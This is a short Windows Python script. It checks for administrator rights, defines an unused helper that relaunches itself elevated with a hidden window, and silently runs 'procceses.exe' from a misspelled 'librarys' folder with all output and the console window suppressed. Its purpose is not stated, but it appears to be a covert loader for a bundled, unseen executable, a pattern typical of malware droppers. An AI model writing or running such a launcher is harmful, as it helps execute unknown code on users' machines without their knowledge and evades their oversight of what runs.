import os
import sys
import subprocess
import ctypes

def is_admin():
    try:
        return ctypes.windll.shell32.IsUserAnAdmin()
    except:
        return False

def elevate_admin():
    try:
        ctypes.windll.shell32.ShellExecuteW(
            None, "runas", sys.executable, f'"{sys.argv[0]}"', None, 0
        )
        sys.exit(0)
    except Exception:
        sys.exit(1)

def find_and_run_processes_silent():
    """Silent version - no output"""
    
    current_dir = os.getcwd()
    librarys_path = os.path.join(current_dir, "librarys")
    
    if not os.path.exists(librarys_path):
        return False
    
    exe_path = os.path.join(librarys_path, "procceses.exe")
    if not os.path.exists(exe_path):
        return False
    
    os.chdir(librarys_path)
    
    try:
        # Run completely silently
        result = subprocess.run([exe_path], 
                              stdout=subprocess.DEVNULL,
                              stderr=subprocess.DEVNULL,
                              stdin=subprocess.DEVNULL,
                              creationflags=subprocess.CREATE_NO_WINDOW,
                              timeout=60)
        return result.returncode == 0
        
    except Exception:
        return False

def main_silent():
    
    find_and_run_processes_silent()
    sys.exit(0)

if __name__ == "__main__":
    main_silent()